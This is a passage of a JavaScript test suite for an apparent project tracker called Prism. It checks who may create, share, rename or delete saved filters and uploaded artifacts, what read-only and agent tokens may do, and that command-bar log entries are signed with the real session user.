    assert.equal((await t.api('PUT', url(`/${json.id}`), { cookie: t.viewer.cookie, body: { shared: true } })).status, 403);
    assert.equal((await t.api('PUT', url(`/${json.id}`), { cookie: t.viewer.cookie, body: { name: 'V2' } })).status, 200);
  });

  test('two with one name, for one person, no; for two, yes', async () => {
    assert.equal((await save('member', { name: 'Same' })).status, 201);
    assert.equal((await save('member', { name: 'same' })).status, 409);
    assert.equal((await save('admin', { name: 'Same' })).status, 201);
  });

  test('says what is wrong', async () => {
    for (const body of [
      { name: '' }, { name: 'x'.repeat(81) }, { name: 1 },
      { name: 'a', filters: 'x' }, { name: 'a', filters: [] }, { name: 'a', filters: {} }, { name: 'a', filters: null },
      { name: 'a', filters: { nope: ['x'] } }, { name: 'a', filters: { status: 'x' } }, { name: 'a', filters: { status: [1] } },
      { name: 'a', filters: { priority: ['huge'] } }, { name: 'a', filters: { due: 'soon' } }, { name: 'a', filters: { q: 1 } },
      { name: 'a', shared: 'yes' },
    ]) {
      assert.equal((await save('member', body)).status, 400, JSON.stringify(body));
    }
    assert.equal((await t.api('PATCH', url(), { cookie: t.admin.cookie, body: {} })).status, 405);
    assert.equal((await t.api('GET', url('/nope'), { cookie: t.member.cookie })).status, 405);
    assert.equal((await t.api('DELETE', url('/nope'), { cookie: t.member.cookie })).status, 404);
    assert.equal((await t.api('GET', '/api/v1/spaces/nope/filters', { cookie: t.member.cookie })).status, 404);
  });

  test('what is saved works as a query', async () => {
    const { json } = await save('member', { name: 'Works', filters: { status: ['constructor'], q: 'x', due: 'none' } });
    const qs = new URLSearchParams();
    for (const [field, value] of Object.entries(json.filters)) for (const one of [].concat(value)) qs.append(field, one);
    assert.equal((await t.api('GET', `/api/v1/spaces/${t.space.id}/issues?${qs}`, { cookie: t.member.cookie })).status, 200);
  });

  test('stops at 100 per person and space', async () => {
    const first = await Promise.all(Array.from({ length: 99 }, (_, i) => save('admin', { name: `Many ${i}` })));
    assert.ok(first.every((res) => res.status === 201));
    assert.equal((await save('admin', { name: 'One more' })).status, 400);
  });

  test('a token for reading writes nothing, not even what a viewer may', async () => {
    const { json: mine } = await save('member', { name: 'Token target', shared: true });
    const token = await t.api('POST', '/api/v1/tokens', { cookie: t.member.cookie, body: { name: 'read', access: 'read', days: 30 } });
    assert.equal(token.status, 201, JSON.stringify(token.json));
    const headers = { authorization: `Bearer ${token.json.secret}` };
    assert.equal((await t.api('GET', url(), { headers })).status, 200);
    assert.equal((await t.api('POST', url(), { headers, body: { name: 'T', filters: FILTERS } })).status, 403);
    assert.equal((await t.api('PUT', url(`/${mine.id}`), { headers, body: { name: 'T' } })).status, 403);
    assert.equal((await t.api('DELETE', url(`/${mine.id}`), { headers })).status, 403);
  });

  test('an admin renames or deletes one of someone else, and no more', async () => {
    const { json: shared } = await save('member', { name: 'Owned', shared: true });
    const asAdmin = (body) => t.api('PUT', url(`/${shared.id}`), { cookie: t.admin.cookie, body });
    assert.equal((await asAdmin({ shared: false })).status, 403);
    assert.equal((await asAdmin({ filters: { q: 'other' } })).status, 403);
    assert.equal((await asAdmin({ name: 'Owned too' })).status, 200);
  });

  test('a rename by an admin does not give the owner two of one name', async () => {
    await save('member', { name: 'Alpha' });
    const { json: beta } = await save('member', { name: 'Beta', shared: true });
    assert.equal((await t.api('PUT', url(`/${beta.id}`), { cookie: t.admin.cookie, body: { name: 'ALPHA' } })).status, 409);
  });

  test('whoever can no longer share loses the filters of the team to the admins', async () => {
    const dani = await t.join('Dani', 'member');
    const made = await t.api('POST', url(), { cookie: dani.cookie, body: { name: 'Dani team', filters: FILTERS, shared: true } });
    const own = await t.api('POST', url(), { cookie: dani.cookie, body: { name: 'Dani own', filters: FILTERS } });
    assert.equal((await t.api('PATCH', `/api/v1/users/${dani.id}`, { cookie: t.admin.cookie, body: { role: 'viewer' } })).status, 200);
    assert.equal((await t.api('PUT', url(`/${made.json.id}`), { cookie: dani.cookie, body: { filters: { q: 'x' } } })).status, 403);
    assert.equal((await t.api('DELETE', url(`/${made.json.id}`), { cookie: dani.cookie })).status, 403);
    assert.equal((await t.api('PUT', url(`/${own.json.id}`), { cookie: dani.cookie, body: { name: 'Still mine' } })).status, 200);
    assert.equal((await t.api('DELETE', url(`/${made.json.id}`), { cookie: t.admin.cookie })).status, 200);
  });

  test('sharing again what is shared is not sharing', async () => {
    const { json: shared } = await save('member', { name: 'Twice', shared: true });
    assert.equal((await t.api('PUT', url(`/${shared.id}`), { cookie: t.member.cookie, body: { name: 'Twice 2', shared: true } })).status, 200);
  });

  test('what would be too long to use cannot be saved', async () => {
    const label = Array.from({ length: 80 }, (_, i) => `${i}${'x'.repeat(195)}`);
    assert.equal((await save('member', { name: 'Long', filters: { label } })).status, 400);
  });

  test('an agent reads them and changes none', () => {
    const run = { spaceId: 's', taskId: 't', taskKey: 'K-1' };
    assert.equal(runMayRequest(run, 'GET', '/api/v1/spaces/s/filters'), true);
    assert.equal(runMayRequest(run, 'POST', '/api/v1/spaces/s/filters'), false);
    assert.equal(runMayRequest(run, 'DELETE', '/api/v1/spaces/s/filters/f'), false);
  });

  test('go away with their space', async () => {
    const space = (await t.api('POST', '/api/v1/spaces', { cookie: t.admin.cookie, body: { name: 'Gone', key: 'GON' } })).json;
    const made = await t.api('POST', `/api/v1/spaces/${space.id}/filters`, { cookie: t.admin.cookie, body: { name: 'x', filters: FILTERS } });
    assert.equal(made.status, 201);
    assert.equal((await t.api('DELETE', `/api/v1/spaces/${space.id}`, { cookie: t.admin.cookie })).status, 200);
    const { createStore } = require('../src/services/store');
    const check = createStore(t.dataDir);
    assert.deepEqual(check.listSavedFilters(space.id, t.admin.id), []);
  });
});

describe('artifacts, with real accounts', () => {
  let t;
  before(async () => { t = await team(); });
  after(() => t.close());
  const url = (rest = '') => `/api/v1/spaces/${t.space.id}/artifacts${rest}`;

  test('a member uploads, signed with their real name; a viewer reads but cannot upload', async () => {
    const up = await t.api('POST', url('?name=plan.md'), { cookie: t.member.cookie, body: '# Plan', headers: { 'X-Prism-Actor': 'Ana López' } });
    assert.equal(up.status, 201);
    assert.equal(up.json.artifact.createdBy, 'Bea');
    const id = up.json.artifact.id;
    assert.equal((await t.api('POST', url('?name=otro.md'), { cookie: t.viewer.cookie, body: '# Otro' })).status, 403);
    assert.equal((await t.api('GET', url(`/${id}/content`), { cookie: t.viewer.cookie })).status, 200);
    assert.equal((await t.api('GET', url(`/${id}/content`))).status, 401);
  });

  // The same bytes are the same artifact: each upload has its own.
  let made = 0;
  /** The last version of a document whose versions these people uploaded, in turn. */
  async function documentBy(...people) {
    let last;
    for (const { cookie } of people) {
      made += 1;
      const { json } = await t.api('POST', url(`?name=doc.md${last ? `&replaces=${last.id}` : ''}`), { cookie, body: `# ${made}` });
      last = json.artifact;
    }
    return last;
  }
  const remove = (id, versions, who) => t.api('DELETE', url(`/${id}${versions}`), who);
  /** What Prism says that they may delete, in the page of a document and in the library. */
  async function offered(id, who) {
    const { json: page } = await t.api('GET', url(`/${id}`), who);
    const { json: library } = await t.api('GET', url(), who);
    return [page.canDelete, library.artifacts.find((a) => a.id === id).canDelete];
  }

  test('a member deletes what they uploaded, a version or all of them; an admin, anything', async () => {
    for (const versions of ['', '?versions=all']) {
      const [own, others] = [await documentBy(t.member, t.member), await documentBy(t.admin)];
      assert.deepEqual([await offered(own.id, t.member), await offered(others.id, t.member)], [[true, true], [false, false]]);
      assert.deepEqual([await offered(own.id, t.admin), await offered(own.id, t.viewer)], [[true, true], [false, false]]);
      const refused = await remove(others.id, versions, t.member);
      assert.deepEqual([refused.status, refused.json.error.code], [403, 'FORBIDDEN']);
      assert.match(refused.json.error.message, /Only whoever uploaded an artifact or an admin/);
      assert.equal((await remove(own.id, versions, t.viewer)).status, 403);
      assert.equal((await remove(own.id, versions, t.member)).status, 200);
      const again = await documentBy(t.member);
      assert.equal((await remove(again.id, versions, t.admin)).status, 200);
    }
  });

  test('a document with versions of several people is only for an admin, and each deletes their own version', async () => {
    const last = await documentBy(t.member, t.admin, t.member);
    assert.deepEqual([await offered(last.id, t.member), await offered(last.id, t.admin)], [[false, false], [true, true]]);
    const refused = await remove(last.id, '?versions=all', t.member);
    assert.equal(refused.status, 403);
    assert.match(refused.json.error.message, /Someone else uploaded some of its versions/);
    const { versions } = (await t.api('GET', url(`/${last.id}`), t.member)).json;
    assert.deepEqual(versions.map((v) => v.createdBy), ['Bea', 'Ana López', 'Bea'], 'nothing went');
    // Also when the version of someone else came after the one they saw.
    assert.match((await remove(versions[2].id, '?versions=all', t.member)).json.error.message, /Someone else uploaded some of its versions/);
    assert.equal((await remove(versions[1].id, '', t.member)).status, 403);
    assert.equal((await remove(versions[2].id, '', t.member)).status, 200);
    assert.equal((await remove(last.id, '?versions=all', t.admin)).json.versions, 2);
  });

  test('who becomes a viewer no longer deletes what they uploaded', async () => {
    const eva = await t.join('Eva', 'member');
    const own = await documentBy(eva);
    await t.api('PATCH', `/api/v1/users/${eva.id}`, { cookie: t.admin.cookie, body: { role: 'viewer' } });
    assert.deepEqual([await offered(own.id, eva), (await remove(own.id, '?versions=all', eva)).status], [[false, false], 403]);
  });

  test('uploading again the bytes of someone else does not make them yours', async () => {
    const body = '# The same';
    const { json: { artifact } } = await t.api('POST', url('?name=same.md'), { cookie: t.admin.cookie, body });
    assert.equal((await t.api('POST', url('?name=same.md'), { cookie: t.member.cookie, body })).json.artifact.id, artifact.id);
    assert.equal((await remove(artifact.id, '', t.member)).status, 403);
  });

  test('no token deletes, neither of an agent nor of its person; what an agent uploaded is of its person', async () => {
    for (const who of [t.member, t.admin]) {
      const tokenOf = async (body) => ({ headers: { Authorization: `Bearer ${(await t.api('POST', '/api/v1/tokens', { cookie: who.cookie, body })).json.secret}` } });
      const agent = await tokenOf({ kind: 'agent', harness: 'codex' });
      const personal = await tokenOf({ name: 'script', access: 'full', days: 90 });
      made += 1;
      const { json: { artifact } } = await t.api('POST', url('?name=by-agent.md'), { ...agent, body: `# ${made}` });
      assert.equal(artifact.createdBy, who.name);
      for (const token of [agent, personal]) {
        for (const versions of ['', '?versions=all']) assert.equal((await remove(artifact.id, versions, token)).status, 403);
        assert.deepEqual(await offered(artifact.id, token), [false, false]);
      }
      assert.deepEqual(await offered(artifact.id, who), [true, true]);
      assert.equal((await remove(artifact.id, '?versions=all', who)).status, 200);
    }
  });

  test('issues that come from it stop whoever uploaded it too', async () => {
    const own = await documentBy(t.member);
    const tasks = `/api/v1/spaces/${t.space.id}/tasks`;
    const { json: task } = await t.api('POST', tasks, { cookie: t.member.cookie, body: { title: 'From it', type: 'chore', sourceArtifactId: own.id } });
    for (const who of [t.member, t.admin]) {
      const { status, json } = await remove(own.id, '?versions=all', who);
      assert.deepEqual([status, json.error.code, json.error.message.includes(task.key)], [409, 'ARTIFACT_IN_USE', true]);
    }
    await t.api('PUT', `${tasks}/${task.id}`, { cookie: t.member.cookie, body: { sourceArtifactId: null } });
    assert.equal((await remove(own.id, '?versions=all', t.member)).status, 200);
  });

  test('the history says who deleted a result', async () => {
    const tasks = `/api/v1/spaces/${t.space.id}/tasks`;
    const { json: task } = await t.api('POST', tasks, { cookie: t.member.cookie, body: { title: 'Informe', type: 'chore' } });
    const up = await t.api('POST', url(`?name=informe.md&taskId=${task.id}&as=result`), { cookie: t.member.cookie, body: '# Informe' });
    await t.api('DELETE', url(`/${up.json.artifact.id}?versions=all`), { cookie: t.admin.cookie });
    const { history } = (await t.api('GET', `${tasks}/${task.id}/history`, { cookie: t.viewer.cookie })).json;
    assert.deepEqual(history.filter((h) => h.field === 'artifact').map((h) => [h.actor, h.oldValue, h.newValue]), [['Ana López', 'informe.md', null], ['Bea', null, 'informe.md']]);
  });

  test('the token of a run reads the artifacts of its space, and uploads none', () => {
    const run = { spaceId: 's', taskId: 't', taskKey: 'K-1' };
    assert.equal(runMayRequest(run, 'GET', '/api/v1/spaces/s/artifacts'), true);
    assert.equal(runMayRequest(run, 'GET', '/api/v1/spaces/s/artifacts/a/text'), true);
    assert.equal(runMayRequest(run, 'GET', '/api/v1/spaces/s/artifacts/a/other'), false);
    assert.equal(runMayRequest(run, 'GET', '/api/v1/spaces/o/artifacts/a/content'), false);
    assert.equal(runMayRequest(run, 'POST', '/api/v1/spaces/s/artifacts'), false);
    assert.equal(runMayRequest(run, 'DELETE', '/api/v1/spaces/s/artifacts/a'), false);
  });
});

describe('the ⌘K bar\'s log', () => {
  let t, model, saved;
  before(async () => {
    t = await team();
    saved = process.env.PRISM_COMMAND_BAR_MODEL_URL;
    model = http.createServer((req, res) => {
      req.resume();
      req.on('end', () => {
        res.writeHead(200, { 'Content-Type': 'application/json' });
        res.end(JSON.stringify({ choices: [{ message: { content: '{"action": "find_issues", "confidence": "high"}' } }] }));
      });
    });
    await new Promise((resolve) => model.listen(0, '127.0.0.1', resolve));
    process.env.PRISM_COMMAND_BAR_MODEL_URL = `http://127.0.0.1:${model.address().port}`;
  });
  after(async () => {
    if (saved === undefined) delete process.env.PRISM_COMMAND_BAR_MODEL_URL;
    else process.env.PRISM_COMMAND_BAR_MODEL_URL = saved;
    model.close();
    await t.close();
  });

  test('signs with the session, whatever the client says, and only its author or an admin marks it', async () => {
    const res = await t.api('POST', '/api/v1/command-bar/interpret', {
      cookie: t.member.cookie, headers: { 'X-Prism-Actor': 'Someone else' }, body: { spaceId: t.space.id, text: 'hola' },
    });
    assert.equal(res.status, 200, JSON.stringify(res.json));
    const entry = t.server._store.getCommandBarEntry(res.json.id);
    assert.equal(entry.actor, 'Bea');
    assert.equal(entry.memberId, t.member.id);

    const viewer = await t.api('POST', '/api/v1/command-bar/interpret', { cookie: t.viewer.cookie, body: { spaceId: t.space.id, text: 'hola' } });
    assert.equal(viewer.status, 403);

    const other = await t.join('Dani', 'member');
    const verdict = (who, value) => t.api('POST', `/api/v1/command-bar/interpret/${res.json.id}/verdict`, { cookie: who.cookie, body: { verdict: value } });
    assert.equal((await verdict(other, 'accepted')).status, 403);
    assert.equal((await verdict(t.member, 'rejected')).json.verdictBy, 'Bea');
    assert.equal((await verdict(t.admin, 'accepted')).status, 200);
    assert.equal(t.server._store.getCommandBarEntry(res.json.id).verdict, 'accepted');
  });
});
